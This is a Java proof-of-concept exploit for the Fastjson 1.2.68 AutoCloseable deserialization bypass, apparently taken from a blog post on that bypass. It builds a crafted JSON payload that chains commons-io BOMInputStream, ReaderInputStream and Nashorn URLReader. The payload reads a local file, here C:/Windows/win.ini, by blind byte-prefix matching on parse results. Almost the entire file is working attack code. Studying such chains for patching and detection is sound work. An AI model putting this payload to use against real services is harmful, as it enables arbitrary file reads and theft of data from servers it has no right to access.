package com.nk7.v1268;

import com.alibaba.fastjson.JSON;
import org.apache.commons.io.ByteOrderMark;
import org.apache.commons.io.input.BOMInputStream;

import java.util.Arrays;

/**
 * 博客「1.2.68 绕过」链一：文件读取（BOMInputStream 盲注）
 * 使用 AutoCloseable 放宽限制的漏洞，通过 BOMInputStream 实现文件读取盲注。
 * <p>
 * 前提：
 * 1. 必须以 AutoCloseable.class 为反序列化期望类。
 * 2. 依赖于 commons-io 在 classpath 中。
 */
public class Fastjson1268FileReadPoc {

    public static void main(String[] args) {
        int[][] testBytes = new int[][]{
                {58, 102, 111, 114},
                {59, 102, 111, 114},
                {59, 32, 102, 111, 114}
        };

        for (int[] bytes : testBytes) {
            String payload = buildPayload(bytes);
            System.out.println("bytes=" + Arrays.toString(bytes));
            System.out.println("Payload (AutoCloseable File Read): \n" + payload);
            try {
                AutoCloseable obj = JSON.parseObject(payload, AutoCloseable.class);
                if (obj instanceof BOMInputStream) {
                    BOMInputStream bis = (BOMInputStream) obj;
                    ByteOrderMark bom = bis.getBOM();
                    if (bom == null) {
                        throw new IllegalStateException("NO_MATCH");
                    }
                    System.out.println("MATCH bom=" + formatBom(bom));
                    obj.close();
                } else {
                    System.out.println("type=" + obj.getClass().getName());
                }
            } catch (Throwable t) {
                System.out.println("异常=" + t.getClass().getName() + ": " + t.getMessage());
            }
            System.out.println();
        }
    }


    private static String formatBom(ByteOrderMark bom) {
        if (bom == null) {
            return "null";
        }
        return bom.getCharsetName() + ":" + Arrays.toString(bom.getBytes());
    }

    private static String buildPayload(int[] bytes) {
        StringBuilder bytesJson = new StringBuilder();
        for (int i = 0; i < bytes.length; i++) {
            if (i > 0) {
                bytesJson.append(", ");
            }
            bytesJson.append(bytes[i]);
        }

        return "{\n"
                + "  \"@type\": \"java.lang.AutoCloseable\",\n"
                + "  \"@type\": \"org.apache.commons.io.input.BOMInputStream\",\n"
                + "  \"delegate\": {\n"
                + "    \"@type\": \"org.apache.commons.io.input.ReaderInputStream\",\n"
                + "    \"reader\": {\n"
                + "      \"@type\": \"jdk.nashorn.api.scripting.URLReader\",\n"
                + "      \"url\": \"file:///C:/Windows/win.ini\"\n"
                + "    },\n"
                + "    \"charsetName\": \"UTF-8\",\n"
                + "    \"bufferSize\": 1024\n"
                + "  },\n"
                + "  \"boms\": [{\"charsetName\": \"UTF-8\", \"bytes\": [" + bytesJson + "]}]\n"
                + "}";
    }
}
